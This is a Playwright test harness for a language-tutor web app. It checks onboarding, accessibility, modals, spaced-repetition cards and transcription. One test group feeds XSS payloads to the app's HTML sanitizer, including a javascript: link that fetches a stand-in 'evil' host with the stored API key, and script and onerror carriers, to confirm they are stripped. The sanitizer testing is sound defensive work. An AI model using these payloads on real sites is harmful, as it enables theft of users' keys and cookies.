#!/usr/bin/env node
// Watson Tutor — headless regression/verification harness.
//
// Boots the app's REAL static server (serve.py's UTF8Handler, so MIME behaviour
// is exercised too) on an OS-assigned free port, drives it with the cached
// Playwright chromium, asserts the security/a11y/resilience/render guarantees
// shipped in rounds 1–4, then tears the server down. Exits non-zero on any
// failed assertion.
//
// Run:  node test/serve-and-test.mjs        (from the repo root)
//   or: ./run-tests.sh
//
// NEW file — does not touch index.html / serve.py. See test/README.md for the
// coverage boundary (anything needing a live Gemini key / real mic is out).

import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';
import { createRequire } from 'node:module';
import { readFileSync } from 'node:fs';

const __dirname = dirname(fileURLToPath(import.meta.url));
const REPO = resolve(__dirname, '..');

// Cached Playwright (chromium-1223 already downloaded). CommonJS → default import.
const require = createRequire(import.meta.url);
const PW_PATH = process.env.PLAYWRIGHT_PATH ||
  `${process.env.HOME}/playwright-icloud/node_modules/playwright/index.js`;
let chromium;
try {
  ({ chromium } = require(PW_PATH));
} catch (e) {
  console.error(`\nCannot load Playwright from ${PW_PATH}\n` +
    `Set PLAYWRIGHT_PATH or install playwright. Original error:\n  ${e.message}\n`);
  process.exit(2);
}

// ── tiny assertion runner ────────────────────────────────────────────────────
const results = [];
let currentGroup = '(root)';
function group(name) { currentGroup = name; console.log(`\n▸ ${name}`); }
async function test(name, fn) {
  try {
    await fn();
    results.push({ group: currentGroup, name, ok: true });
    console.log(`  ✓ ${name}`);
  } catch (err) {
    results.push({ group: currentGroup, name, ok: false, err: err.message || String(err) });
    console.log(`  ✗ ${name}\n      ${err.message || err}`);
  }
}
function assert(cond, msg) { if (!cond) throw new Error(msg || 'assertion failed'); }
function eq(actual, expected, msg) {
  if (actual !== expected) throw new Error(`${msg || 'eq'}: expected ${JSON.stringify(expected)}, got ${JSON.stringify(actual)}`);
}

// ── boot serve.py's handler on a free port (no edit to serve.py) ─────────────
function startServer() {
  const py = spawn('python3', ['-c',
    "import serve, http.server\n" +
    "srv = http.server.HTTPServer(('127.0.0.1', 0), serve.UTF8Handler)\n" +
    "print('PORT=%d' % srv.server_address[1], flush=True)\n" +
    "srv.serve_forever()\n"
  ], { cwd: REPO });
  return new Promise((res, rej) => {
    const t = setTimeout(() => { py.kill('SIGKILL'); rej(new Error('server start timeout')); }, 10000);
    let errbuf = '';
    py.stdout.on('data', d => {
      const m = String(d).match(/PORT=(\d+)/);
      if (m) { clearTimeout(t); res({ py, port: +m[1] }); }
    });
    py.stderr.on('data', d => { errbuf += d; });  // swallow access log; surface only on failure
    py.on('exit', code => { clearTimeout(t); rej(new Error(`server exited (${code}) before ready\n${errbuf}`)); });
  });
}

// Fresh isolated browser context with console/pageerror/requestfailed collectors.
async function freshPage(browser, { seed } = {}) {
  const context = await browser.newContext();
  const consoleErrors = [], pageErrors = [], failedReq = [];
  if (seed) await context.addInitScript(seed);  // runs before page scripts → seeds localStorage
  const page = await context.newPage();
  page.on('console', m => { if (m.type() === 'error') consoleErrors.push(m.text()); });
  page.on('pageerror', e => pageErrors.push(String(e.message || e)));
  page.on('requestfailed', r => failedReq.push(`${r.url()} :: ${r.failure()?.errorText || ''}`));
  return { context, page, consoleErrors, pageErrors, failedReq };
}

const BASE = (port) => `http://127.0.0.1:${port}/`;

// localStorage seed for the "returning user" home state + one due SRS card so the
// review deck genuinely renders without any live session / Gemini key.
const RETURNING_SEED = () => {
  localStorage.setItem('watson_native_lang', 'en');
  localStorage.setItem('watson_selected_langs', JSON.stringify(['es', 'ja']));
  localStorage.setItem('watson_srs_cards', JSON.stringify([
    { word: 'hola', lang: 'spanish', meaning: 'hello', reading: '', romaji: '',
      stability: 2, difficulty: 5, due: '2020-01-01', reps: 1, lapses: 0 }
  ]));
};

async function main() {
  const { py, port } = await startServer();
  console.log(`server up on ${port} (serve.py UTF8Handler)`);
  const browser = await chromium.launch({ headless: true });

  try {
    // ════════════════════════════════════════════════════════════════════════
    group('Landing — fresh user (native-language picker)');
    const fresh = await freshPage(browser);
    await fresh.page.goto(BASE(port), { waitUntil: 'load' });
    await fresh.page.waitForTimeout(1200);

    await test('0 console errors, 0 page errors, 0 failed requests on load', () => {
      assert(fresh.consoleErrors.length === 0, `console.error: ${JSON.stringify(fresh.consoleErrors)}`);
      assert(fresh.pageErrors.length === 0, `pageerror: ${JSON.stringify(fresh.pageErrors)}`);
      assert(fresh.failedReq.length === 0, `requestfailed: ${JSON.stringify(fresh.failedReq)}`);
    });

    await test('onboarding native-language picker is the active screen', async () => {
      const active = await fresh.page.$eval('#onboardNative', e => e.classList.contains('active'));
      assert(active, '#onboardNative is not active on a fresh load');
    });

    await test('picker renders all 8 native languages (EN/ES/ZH/KO/AR/FR/JA/RU)', async () => {
      const labels = await fresh.page.$$eval('#nativeLangList .onboard-item', els =>
        els.map(e => e.textContent.trim()));
      eq(labels.length, 8, 'native-language option count');
      // NATIVE_LANGS labels are endonyms; check the 8 expected scripts are present.
      const joined = labels.join(' | ');
      for (const tok of ['English', 'Español', '中文', '한국어', 'العربية', 'Français', '日本語', 'Русский']) {
        assert(joined.includes(tok), `missing native option "${tok}" in: ${joined}`);
      }
    });

    // ──────────────────────────────────────────────────────────────────────
    group('sanitizeHtml — XSS / key-exfil guard (S2)');
    const S = async (html, tags) =>
      fresh.page.evaluate(([h, t]) => {
        if (typeof window.sanitizeHtml !== 'function') throw new Error('window.sanitizeHtml is not a function (regressed?)');
        return window.sanitizeHtml(h, t || undefined);
      }, [html, tags]);

    await test('strips <script> entirely, keeps surrounding text', async () => {
      const out = await S('<script>alert(document.cookie)</script>Hello');
      assert(!/script/i.test(out), `script survived: ${out}`);
      assert(!/alert/i.test(out), `script body survived: ${out}`);
      assert(out.includes('Hello'), `text lost: ${out}`);
    });

    await test('strips onerror= and the <img> carrier', async () => {
      const out = await S('<img src=x onerror="alert(1)">');
      assert(!/onerror/i.test(out), `onerror survived: ${out}`);
      assert(!/<img/i.test(out), `<img> survived: ${out}`);
      assert(!/alert/i.test(out), `payload survived: ${out}`);
    });

    await test('strips javascript: URL (and href) but keeps link text', async () => {
      const out = await S('<a href="javascript:fetch(\'//evil/?k=\'+localStorage.watson_api_key)">click</a>');
      assert(!/javascript:/i.test(out), `javascript: URL survived: ${out}`);
      assert(!/href/i.test(out), `href survived: ${out}`);
      assert(out.includes('click'), `link text lost: ${out}`);
    });

    await test('strips on*= handlers from an otherwise-allowed tag (<b>)', async () => {
      const out = await S('<b onclick="steal()">bold</b>');
      assert(!/onclick/i.test(out), `onclick survived: ${out}`);
      assert(/<b>\s*bold\s*<\/b>/i.test(out), `<b> not preserved cleanly: ${out}`);
    });

    await test('keeps <ruby>/<rt> furigana markup', async () => {
      const out = await S('<ruby>水<rt>みず</rt></ruby>');
      assert(/<ruby>/i.test(out) && /<rt>/i.test(out), `ruby markup dropped: ${out}`);
      assert(out.includes('みず'), `reading lost: ${out}`);
    });

    await test('keeps basic markdown output tags (strong/em/code)', async () => {
      const out = await S('<strong>a</strong> <em>b</em> <code>c</code>');
      assert(/<strong>a<\/strong>/i.test(out), `strong lost: ${out}`);
      assert(/<em>b<\/em>/i.test(out), `em lost: ${out}`);
      assert(/<code>c<\/code>/i.test(out), `code lost: ${out}`);
    });

    await test('removes nested <iframe>, unwraps disallowed wrappers, strips handlers', async () => {
      const out = await S('<div onmouseover="x"><span onload="y">deep</span><iframe src="//evil"></iframe></div>');
      assert(!/iframe/i.test(out), `iframe survived: ${out}`);
      assert(!/onmouseover/i.test(out), `onmouseover survived: ${out}`);
      assert(!/onload/i.test(out), `onload survived: ${out}`);
      assert(out.includes('deep'), `inner text lost: ${out}`);
      assert(/<span>deep<\/span>/i.test(out), `allowed <span> not preserved: ${out}`);
    });

    await test('RUBY-only mode (pronunciation line) drops <b>/<script>, keeps <ruby>', async () => {
      const out = await S('<b>x</b><script>bad()</script><ruby>日<rt>ひ</rt></ruby>', ['ruby', 'rt', 'rb', 'rp']);
      assert(!/script/i.test(out), `script survived ruby-mode: ${out}`);
      assert(!/<b>/i.test(out), `<b> survived ruby-mode: ${out}`);
      assert(/<ruby>/i.test(out) && /<rt>/i.test(out), `ruby dropped in ruby-mode: ${out}`);
      assert(out.includes('x'), `text from unwrapped <b> lost: ${out}`);
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Design token — AA contrast (A5)');
    await test('--text3 equals the AA value #988b7c', async () => {
      const v = await fresh.page.evaluate(() =>
        getComputedStyle(document.documentElement).getPropertyValue('--text3').trim());
      eq(v, '#988b7c', '--text3');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Icon buttons carry accessible names (A1)');
    await test('mic / end / settings / cheat / auto-breakdown / case-board toggle all labelled', async () => {
      const ids = ['micBtn', 'endBtn', 'settingsBtn', 'cheatBtn', 'autoBreakBtn', 'cbMobileToggle'];
      const missing = await fresh.page.evaluate((ids) => {
        return ids.filter(id => {
          const el = document.getElementById(id);
          if (!el) return true;
          const label = (el.getAttribute('aria-label') || '').trim();
          const title = (el.getAttribute('title') || '').trim();
          return !label && !title;
        });
      }, ids);
      assert(missing.length === 0, `icon buttons without aria-label/title: ${JSON.stringify(missing)}`);
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Status dot is a live toggle, not permanently hidden (B1)');
    await test('setConnStatus shows the dot with a title, and "off" hides it', async () => {
      const r = await fresh.page.evaluate(() => {
        const dot = document.getElementById('statusDot');
        if (!dot) return { err: 'no #statusDot' };
        if (typeof window.setConnStatus !== 'function') return { err: 'no setConnStatus' };
        window.setConnStatus('connecting');
        const onDisplay = getComputedStyle(dot).display;
        const onTitle = dot.getAttribute('title') || '';
        window.setConnStatus('connected');
        const connTitle = dot.getAttribute('title') || '';
        window.setConnStatus('off');
        const offDisplay = getComputedStyle(dot).display;
        return { onDisplay, onTitle, connTitle, offDisplay };
      });
      assert(!r.err, r.err);
      assert(r.onDisplay !== 'none', `dot stayed display:none while connecting (B1 regressed): ${r.onDisplay}`);
      assert(r.onTitle.length > 0, 'connecting state has no title');
      assert(r.connTitle.length > 0, 'connected state has no title');
      eq(r.offDisplay, 'none', 'dot should hide again on "off"');
    });

    // ════════════════════════════════════════════════════════════════════════
    group('Home — returning user (controls + settings modal + review deck)');
    const home = await freshPage(browser, { seed: RETURNING_SEED });
    await home.page.goto(BASE(port), { waitUntil: 'load' });
    await home.page.waitForTimeout(1200);

    await test('returning-user load has 0 console/page errors', () => {
      assert(home.consoleErrors.length === 0, `console.error: ${JSON.stringify(home.consoleErrors)}`);
      assert(home.pageErrors.length === 0, `pageerror: ${JSON.stringify(home.pageErrors)}`);
    });

    await test('home renders Case Board / Review Cards / Progress / ⚙ controls', async () => {
      const r = await home.page.evaluate(() => {
        const caseBoard = !!document.getElementById('caseBoard');
        const cbToggle = !!document.getElementById('cbMobileToggle');
        const settings = !!document.getElementById('settingsBtn');
        const progress = [...document.querySelectorAll('button')]
          .some(b => /progress/i.test(b.textContent) && /showProgress/.test(b.getAttribute('onclick') || ''));
        const reviewCards = !!document.getElementById('tab-cards') ||
          /review cards/i.test(document.getElementById('caseBoard')?.textContent || '');
        const tabBarVisible = document.getElementById('tabBar')?.classList.contains('visible') || false;
        return { caseBoard, cbToggle, settings, progress, reviewCards, tabBarVisible };
      });
      assert(r.caseBoard, 'Case Board sidebar (#caseBoard) missing');
      assert(r.cbToggle, 'Case Board toggle (#cbMobileToggle) missing');
      assert(r.settings, 'Settings button (#settingsBtn) missing');
      assert(r.progress, 'Progress nav control missing');
      assert(r.reviewCards, 'Review Cards entrypoint missing');
      assert(r.tabBarVisible, 'tab bar not visible for returning user');
    });

    await test('settings modal: opens with role=dialog + aria-modal', async () => {
      await home.page.click('#settingsBtn');
      await home.page.waitForFunction(() =>
        document.getElementById('settingsModal').classList.contains('active'), { timeout: 3000 });
      const r = await home.page.evaluate(() => {
        const dlg = document.querySelector('#settingsModal .modal');
        return {
          active: document.getElementById('settingsModal').classList.contains('active'),
          role: dlg?.getAttribute('role'),
          ariaModal: dlg?.getAttribute('aria-modal'),
        };
      });
      assert(r.active, 'modal not active after click');
      eq(r.role, 'dialog', 'modal role');
      eq(r.ariaModal, 'true', 'aria-modal');
    });

    await test('settings modal: focus is trapped inside while open (Tab cycles)', async () => {
      // openSettings moves focus into the dialog (rAF → #apiKeyInput); wait for it.
      await home.page.waitForFunction(() => {
        const m = document.getElementById('settingsModal');
        return m.classList.contains('active') && m.contains(document.activeElement);
      }, { timeout: 3000 });
      for (let i = 0; i < 20; i++) {
        await home.page.keyboard.press('Tab');
        const inside = await home.page.evaluate(() =>
          document.getElementById('settingsModal').contains(document.activeElement));
        assert(inside, `focus escaped the modal after ${i + 1} Tab(s) — focus-trap regressed`);
      }
    });

    await test('settings modal: Esc closes it', async () => {
      await home.page.keyboard.press('Escape');
      await home.page.waitForFunction(() =>
        !document.getElementById('settingsModal').classList.contains('active'), { timeout: 3000 });
      const active = await home.page.$eval('#settingsModal', e => e.classList.contains('active'));
      assert(!active, 'Esc did not close the settings modal');
    });

    await test('Review Cards deck renders without a live session', async () => {
      const r = await home.page.evaluate(() => {
        if (typeof window.showSrsReview !== 'function') return { err: 'no showSrsReview' };
        window.showSrsReview();  // seeded a due card → must activate + render
        return {
          active: document.getElementById('reviewCardsScreen').classList.contains('active'),
          body: (document.getElementById('srsBody') || {}).innerHTML || '',
        };
      });
      assert(!r.err, r.err);
      assert(r.active, 'reviewCardsScreen did not become active');
      assert(/srs-card-word/.test(r.body) && r.body.includes('hola'),
        `seeded card did not render: ${r.body.slice(0, 200)}`);
    });

    // ════════════════════════════════════════════════════════════════════════
    // HEADLINE CLAIMS — acceptance tests. Sherloque wants proof the product
    // promises actually WORK, not just that the code exists. Some are RED until
    // the fix-lanes land (CEFR-advance=alpha, error-cards=bravo, transcription=
    // delta); the contract each lane must satisfy is in the assertion + cbus.
    group('Headline claim 1 — steers toward the student\'s weaknesses');
    const acc = await freshPage(browser);
    await acc.page.goto(BASE(port), { waitUntil: 'load' });
    await acc.page.waitForTimeout(800);

    await test('buildLessonPrompt weaves in struggled (lapses>0) words AND builds on mastered (stability>10)', async () => {
      const prompt = await acc.page.evaluate(() => {
        localStorage.setItem('watson_srs_cards', JSON.stringify([
          { word: 'pero', meaning: 'but', lang: 'spanish', lapses: 3, stability: 2, difficulty: 6 },
          { word: 'gato', meaning: 'cat', lang: 'spanish', lapses: 0, stability: 15, difficulty: 4 },
        ]));
        localStorage.setItem('watson_sessions', JSON.stringify([{ language: 'spanish' }])); // not first session
        if (typeof window.buildLessonPrompt !== 'function') throw new Error('buildLessonPrompt missing');
        return window.buildLessonPrompt('spanish', { name: 'George' });
      });
      assert(/STRUGGLES WITH/i.test(prompt) && prompt.includes('pero'),
        `struggled word not injected. Prompt excerpt: ${prompt.slice(0, 60)}…`);
      assert(/KNOWS WELL/i.test(prompt) && prompt.includes('gato'),
        `mastered word not injected.`);
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Headline claim 2 — adapts to the student\'s CEFR level');
    await test('prompt reflects a high stored currentLevel (Debater), not Newcomer', async () => {
      const prompt = await acc.page.evaluate(() => {
        localStorage.setItem('watson_learning_profile', JSON.stringify({
          spanish: { currentLevel: 'debater', currentUnit: 0, weaknesses: [], strengths: [],
            gapHistory: [], errorTrend: [], sessionsAnalyzed: 3 }
        }));
        localStorage.setItem('watson_sessions', JSON.stringify([{ language: 'spanish' }]));
        return window.buildLessonPrompt('spanish', { name: 'George' });
      });
      assert(prompt.includes('Debater'), 'prompt does not reflect the Debater level');
      assert(!prompt.includes('Newcomer'), 'prompt still mentions Newcomer at a high level');
    });

    await test('[RED until alpha tutor-fix-cefr] level advances past Newcomer after progression', async () => {
      // alpha contract: advanceProgress(lang) advances ONE curriculum unit per
      // completed session and is idempotent per watson_sessions count (keyed on the
      // lang's session length) — so a FRESH session must be pushed before EACH call.
      // Leaving 'newcomer' requires all 4 units cleared; pure progression is 2
      // sessions/unit → 8 calls → 'traveler' (alpha's recipe B, no mastery needed).
      const r = await acc.page.evaluate(() => {
        localStorage.removeItem('watson_srs_cards');
        localStorage.setItem('watson_learning_profile', JSON.stringify({
          spanish: { currentLevel: 'newcomer', currentUnit: 0, weaknesses: [], strengths: [],
            gapHistory: [], errorTrend: [], sessionsAnalyzed: 0 }
        }));
        if (typeof window.advanceProgress !== 'function')
          return { advanced: false, reason: 'no advanceProgress entrypoint exposed' };
        const sess = [];
        for (let n = 0; n < 8; n++) {
          sess.push({ language: 'spanish' });               // fresh session count each call
          localStorage.setItem('watson_sessions', JSON.stringify(sess));
          window.advanceProgress('spanish');
        }
        const lvl = window.getUserLevel('spanish');
        return { advanced: lvl !== 'newcomer', level: lvl };
      });
      assert(r.advanced, `level did not advance (${r.reason || 'still ' + r.level}). alpha lane: advanceProgress(lang).`);
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Headline claim 3 — remembers learned words (persist + sync)');
    await test('session words persist as SRS cards and are deduped on re-run', async () => {
      const r = await acc.page.evaluate(() => {
        localStorage.removeItem('watson_srs_cards');
        localStorage.setItem('watson_cheat_spanish', JSON.stringify([
          { term: 'tejer', meaning: 'to weave' }, { term: 'regar', meaning: 'to water' },
        ]));
        if (typeof window.generateSrsCardsFromSession !== 'function') throw new Error('generateSrsCardsFromSession missing');
        const first = window.generateSrsCardsFromSession('spanish');
        const persisted = window.getSrsCards().map(c => c.word);
        const second = window.generateSrsCardsFromSession('spanish'); // dedupe
        return { firstCount: first.length, persisted, secondCount: second.length };
      });
      eq(r.firstCount, 2, 'cards minted from session');
      assert(r.persisted.includes('tejer') && r.persisted.includes('regar'), `words not persisted: ${r.persisted}`);
      eq(r.secondCount, 0, 're-running the same session should mint no duplicates');
    });

    await test('watson_srs_cards is in SYNC_KEYS (cards sync across devices)', () => {
      const src = readFileSync(resolve(REPO, 'index.html'), 'utf8');
      const m = src.match(/const SYNC_KEYS\s*=\s*\[([\s\S]*?)\]/);
      assert(m, 'SYNC_KEYS array not found in index.html');
      assert(/['"]watson_srs_cards['"]/.test(m[1]), 'watson_srs_cards is not in SYNC_KEYS — cards would not sync');
      assert(/['"]watson_learning_profile['"]/.test(m[1]), 'watson_learning_profile is not in SYNC_KEYS');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Headline claim 4 — mints error cards from review mistakes');
    const synthReview = readFileSync(
      resolve(REPO, 'test/watson_spanish_review_2026-06-28_synthetic.md'), 'utf8');
    await test('[RED until bravo tutor-r5-srs-scheduler] error cards: source:error, produce-direction, scheduled + deduped', async () => {
      // bravo contract: generateErrorCardsFromReview(reviewText, lang) is ASYNC and
      // sends the debrief to Gemini (srsGeminiWithRetry, JSON {errors:[...]}). The LLM
      // call can't run in CI, so we stub srsGeminiWithRetry + set a fake key — exactly
      // the seam bravo specified. Dedup is by normalised correct-form + lang.
      const r = await acc.page.evaluate(async (md) => {
        localStorage.removeItem('watson_srs_cards');
        localStorage.setItem('watson_api_key', 'test');
        if (typeof window.generateErrorCardsFromReview !== 'function')
          return { ok: false, reason: 'no generateErrorCardsFromReview entrypoint exposed' };
        window.srsGeminiWithRetry = async () => ({ candidates: [{ content: { parts: [{ text:
          JSON.stringify({ errors: [{ said: 'el araña', correct: 'la araña', why: 'araña is feminine', type: 'gender' }] }) }] } }] });
        await window.generateErrorCardsFromReview(md, 'spanish');
        const errCards = window.getSrsCards().filter(c => c.source === 'error');
        await window.generateErrorCardsFromReview(md, 'spanish'); // dedupe pass
        const afterDup = window.getSrsCards().filter(c => c.source === 'error').length;
        return {
          ok: errCards.length > 0,
          count: errCards.length,
          produce: errCards.every(c => c.cardMode === 'produce'),
          scheduled: errCards.every(c => !!c.due),
          deduped: afterDup === errCards.length,
        };
      }, synthReview);
      assert(r.ok, `no source:'error' cards minted (${r.reason || ''}). bravo lane: generateErrorCardsFromReview(md, lang).`);
      assert(r.produce, 'error cards are not in produce direction (cardMode!=="produce")');
      assert(r.scheduled, 'error cards have no due date (not scheduled)');
      assert(r.deduped, 'error cards duplicated on re-run (dedupe failed)');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Headline claim 5 — transcription integrity');
    await test('[RED until delta tutor-fix-speech] partial+final fragments join to clean user text', async () => {
      // delta contract: window.joinTranscriptionFragments(frames) -> string, the same
      // primitive the live ws path (addTranscript + currentTutorTurn) routes through.
      // Gemini 2.5 Live emits INCREMENTAL fragments (not cumulative); the helper also
      // detects cumulative growing-partials (startsWith → replace) for robustness.
      const r = await acc.page.evaluate(() => {
        if (typeof window.joinTranscriptionFragments !== 'function')
          return { ok: false, reason: 'no joinTranscriptionFragments entrypoint exposed' };
        return {
          ok: true,
          incremental: window.joinTranscriptionFragments([' I', ' went', ' to', ' the', ' sto', 're']),
          cumulative: window.joinTranscriptionFragments(['Je', 'Je vou', 'Je voudrais', 'Je voudrais un café']),
          jp: window.joinTranscriptionFragments(['今', '日', 'は']),
          empty: window.joinTranscriptionFragments(['', '  ']),
        };
      });
      assert(r.ok, `${r.reason}. delta lane: expose joinTranscriptionFragments(frames).`);
      eq(r.incremental, 'I went to the store', 'incremental Live fragments not joined cleanly');
      eq(r.cumulative, 'Je voudrais un café', 'cumulative growing-partials not de-duplicated to the final string');
      eq(r.jp, '今日は', 'no-space (JP) fragments must concatenate without inserted spaces');
      eq(r.empty, '', 'empty/garbled fragments should yield empty text (card/feedback path must not consume it)');
    });

    await test('review payload excludes the noisy live text transcript (source-level guard)', () => {
      const src = readFileSync(resolve(REPO, 'index.html'), 'utf8');
      assert(/DO NOT include the text transcript/i.test(src),
        'the review prompt no longer guards against feeding the buggy Live API transcript');
    });

    await acc.context.close();
    await fresh.context.close();
    await home.context.close();
  } finally {
    await browser.close();
    py.kill('SIGTERM');
  }

  // ── summary ────────────────────────────────────────────────────────────────
  const passed = results.filter(r => r.ok).length;
  const failed = results.filter(r => !r.ok);
  console.log(`\n${'─'.repeat(60)}`);
  console.log(`RESULT: ${passed}/${results.length} passed, ${failed.length} failed`);
  if (failed.length) {
    console.log('\nFAILURES:');
    for (const f of failed) console.log(`  ✗ [${f.group}] ${f.name}\n      ${f.err}`);
  }
  process.exit(failed.length ? 1 : 0);
}

main().catch(err => {
  console.error('\nHARNESS ERROR:', err.stack || err);
  process.exit(2);
});
